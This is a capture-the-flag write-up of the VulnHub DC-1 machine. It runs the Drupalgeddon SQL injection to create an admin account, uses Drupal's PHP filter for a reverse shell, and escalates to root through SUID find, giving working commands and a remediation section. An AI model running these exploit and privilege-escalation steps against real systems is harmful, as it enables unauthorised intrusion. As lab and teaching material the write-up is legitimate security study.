# DC-1

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-07 |
| **Techniques** | Enumeration, SQL Injection, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, gobuster, netcat, droopescan |


## Summary

*DC-1 is a beginner Linux box (VulnHub) built around a Drupal 7 CMS on Debian 7. The chain: enumerate the host (nmap → an rpcbind dead-end → a Drupal site), fingerprint Drupal 7.22–7.26 with droopescan, exploit the "Drupalgeddon" SQL injection ([CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704)) to create an administrator account, enable Drupal's PHP filter to run a PHP reverse shell as www-data, upgrade the shell, then escalate to root by abusing the SUID bit on /usr/bin/find with `/bin/bash -p`.*

## Target & scope

- **Platform / source:** VulnHub — DC-1 (local VirtualBox VM)
- **Target:** 192.168.68.112 (MAC 08:00:27:E5:2D:6C → VirtualBox)
- **Exposed services:** SSH 22, HTTP 80, rpcbind 111, RPC status 43904
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

### Network & port scanning

```bash
# host discovery across the subnet
sudo nmap -sS -sV 192.168.68.1/24
# -> box at 192.168.68.112 (MAC 08:00:27:E5:2D:6C -> VirtualBox)

# full TCP port + service scan
sudo nmap -sS -sV -p- 192.168.68.112
```

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | ssh | OpenSSH 6.0p1 Debian 4+deb7u7 |
| 80/tcp | http | Apache httpd 2.2.22 (Debian) |
| 111/tcp | rpcbind | 2-4 (RPC #100000) |
| 43904/tcp | status | 1 (RPC #100024) |

Four candidate vectors: SSH, HTTP, rpcbind, and the RPC status service.

### rpcbind (dead end)

Pursued rpcbind first:

```bash
rpcinfo -p 192.168.68.112
# -> only portmapper (100000) and status (100024)

sudo nmap -sSUC -p111 192.168.68.112
# rpcinfo script: only rpcbind + status; no nfs, no mountd
```

Dead end — with no NFS/mountd registered behind the portmapper, there's nothing to mount or abuse here.

### HTTP — a Drupal site

Opening the site:

- a login page (username + password), with account creation and password-reset
- powered by **Drupal**
- a user named `admin` exists; account creation requires an email address

Directory discovery with gobuster:

```bash
gobuster dir -u http://192.168.68.112 -w /usr/share/wordlists/raft-medium-directories.txt
```

Confirmed a standard Drupal layout — `includes/`, `modules/`, `themes/`, `sites/`, `misc/`, `profiles/`, `scripts/`, plus `node`, `user`, and the tell-tale `README`, `INSTALL`, `COPYRIGHT`, `LICENSE` and `robots` files.

CMS fingerprint with droopescan:

```bash
droopescan scan drupal -u http://192.168.68.112
```

- Plugins: ctools, views, profile, **php**, image
- Themes: seven, garland
- **Possible version(s): 7.22 – 7.26**
- Default admin at `/user/login`

Drupal 7.22–7.26 sits squarely in the range affected by Drupalgeddon.

## Findings

1. **Drupalgeddon — pre-auth SQL injection in Drupal 7 core ([CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704)).** Drupal core 7.0–7.31 is vulnerable to an unauthenticated SQL injection that lets an attacker create an administrator account. The 7.22–7.26 fingerprint is in range. See Concept: SQL Injection (SQLi & SQLMap).
2. **Drupal PHP filter → arbitrary code execution.** Once admin, Drupal's core **PHP filter** module can be enabled and a "PHP code" text format added, letting an administrator execute arbitrary PHP — i.e. admin access becomes server-side code execution (→ reverse shell). See Concept: Shells (Bind, Reverse & Listeners).
3. **SUID root /usr/bin/find.** The find binary carries the SUID bit and is owned by root, so its `-exec` runs commands as root regardless of who launches it — a direct local privilege-escalation primitive.
4. **End-of-life stack.** Debian 7 (wheezy), Apache 2.2.22 and OpenSSH 6.0p1 are long past end-of-life; even setting Drupalgeddon aside, the platform is unpatched.

## Exploitation

Foothold = Drupalgeddon SQLi → admin account → PHP filter → reverse shell as www-data.

The public exploit was an outdated Python 2.7 script, so I **ported it to Python 3** and ran it:

```bash
# creates a new admin account via the CVE-2014-3704 SQL injection
python3.11 Drupalgeddon.py -t http://192.168.68.112 -u newADMIN -p ADMIN
# -> [!] VULNERABLE!   [!] Administrator user created!
# -> Login: newADMIN / ADMIN   at   /?q=node&destination=node
```

Then, logged in as the new admin:

1. Enable the core **PHP filter** module (Modules).
2. Add a **PHP code** text format (Configuration → Text formats).
3. Create/edit content, paste the [pentestmonkey PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell), set it to the PHP format, and hit **Preview** — Drupal evaluates the PHP and fires the shell.
4. Catch it on a netcat listener → shell as **www-data**.

## Proof / flags

```bash
id
# www-data (initial foothold)

cat /root/thefinalflag.txt   # after privesc (below)
```

*\[Add screenshots: the Drupalgeddon "Administrator user created" output, the www-data shell, and the root flag.\]*

## Privilege escalation

Path: **www-data → root** via SUID `find`.

No sudo on this box, and the initial shell wasn't interactive:

```bash
sudo -l
# sudo: command not found

# TTY upgrade (python wasn't available for this step)
script -qc /bin/bash /dev/null
```

Hunt for SUID-root binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
# /bin/mount  /bin/su  /bin/umount  /bin/ping  /bin/ping6
# /usr/bin/passwd  /usr/bin/chsh  /usr/bin/chfn  /usr/bin/newgrp  /usr/bin/gpasswd
# /usr/bin/at  /usr/bin/procmail  /usr/sbin/exim4  /usr/bin/find   <-- interesting
```

`/usr/bin/find` is SUID root, so its `-exec` runs as root. Confirm the bit, then prove root execution before spawning a shell:

```bash
ls -l $(which find)
# -rwsr-xr-x 1 root root 162424 Jan  6  2012 /usr/bin/find    (the 's' = SUID)

find . -maxdepth 0 -exec whoami \;
# root
```

**The [GTFOBins](https://gtfobins.github.io/) technique is to have find -exec a shell — but there were two gotchas on this Debian 7 box:**

```bash
# first attempt (fails)
find . -exec /bin/sh -p \; -quit
# /bin/sh: 0: Illegal option -p   (repeating)
```

Why it failed:

- `/bin/sh` here is **dash**, which resets its effective UID back to the real UID at startup when euid ≠ uid — unless started with `-p` (privileged mode). So a plain `-exec /bin/sh` drops straight back to www-data (the whole reason it "wasn't going to root").
- This dash build doesn't even support `-p` → "Illegal option -p".
- The error repeated because `find .` runs `-exec` once per matched entry, and this old findutils ignored `-quit`, so it looped over every file.

Fix — use **bash** (which honours `-p`) and restrict find to a single match:

```bash
find . -maxdepth 0 -exec /bin/bash -p \;
#   -maxdepth 0  -> match only "." so -exec fires exactly once (one shell)
#   /bin/bash -p -> privileged mode; does NOT drop the inherited root euid
```

Equivalent [Hackingarticles](https://www.hackingarticles.in/) form (single file = single match):

```bash
touch raj
find raj -exec /bin/bash -p \;
```

Verify:

```bash
id
# uid=33(www-data) gid=33(www-data) euid=0(root) ...
#   euid=0 is what matters -> we have root privileges
```

Optional — a full root shell (real uid 0, not just euid), so tools that check the real uid behave:

```bash
find . -maxdepth 0 -exec python -c 'import os,pty; os.setuid(0); pty.spawn("/bin/bash")' \;
# find runs python as root -> os.setuid(0) is permitted -> real root shell
```

Loot:

```bash
cat /root/thefinalflag.txt
```

## Remediation

- **Drupalgeddon SQL injection ([CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704)) — Critical.** Patch Drupal core to 7.32 or later (the SA-CORE-2014-005 fix); keep the CMS and contributed modules on supported versions; a WAF can virtually patch in the interim.
- **Drupal PHP filter module — High.** Don't enable the core PHP filter on production, and don't grant the "use PHP code" permission to normal roles — arbitrary PHP in content is effectively RCE. Apply least-privilege admin roles.
- **SUID bit on /usr/bin/find — Critical.** Remove it (`chmod u-s /usr/bin/find`). Audit SUID/SGID binaries regularly; only a small, essential set should ever be SUID root, and general-purpose tools like find / vim / awk must not be.
- **End-of-life platform — High.** Debian 7, Apache 2.2.22 and OpenSSH 6.0 are unsupported. Upgrade the OS and services and establish patch management.
- **Exposed rpcbind — Low.** If RPC services aren't needed externally, firewall port 111 (and the status port) off the perimeter.

## Lessons & what I looked up

- **Reliance this box:** Hint used — I drove the methodology and **ported the Drupalgeddon exploit from Python 2 to Python 3 myself**, but looked up technique references along the way.
- **What I had to look up:** rpcbind enumeration ([HackTricks](https://book.hacktricks.wiki/)); Drupal enumeration / username enum ([HackTricks](https://book.hacktricks.wiki/)); Drupalgeddon / [CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704) (writeup, [Exploit-DB 34992](https://www.exploit-db.com/exploits/34992)); the [pentestmonkey php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell) run through the PHP filter; and SUID `find` privilege escalation ([Hackingarticles](https://www.hackingarticles.in/)).
- **Biggest learning:** the **dash-vs-bash `-p`** detail — why `-exec /bin/sh` silently drops back to www-data (dash resets euid unless privileged, and this build doesn't even accept `-p`) while `/bin/bash -p` keeps the inherited root euid. That one nuance was the difference between "it didn't work" and a root shell. Pair it with `-maxdepth 0` so `-exec` fires once instead of looping.
- **Gap to close next:** spot a Drupal version → Drupalgeddon instantly, and recall the SUID-find + `-maxdepth 0` + `/bin/bash -p` chain from memory without the reference.

---

Related: Concept: SQL Injection (SQLi & SQLMap) · Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
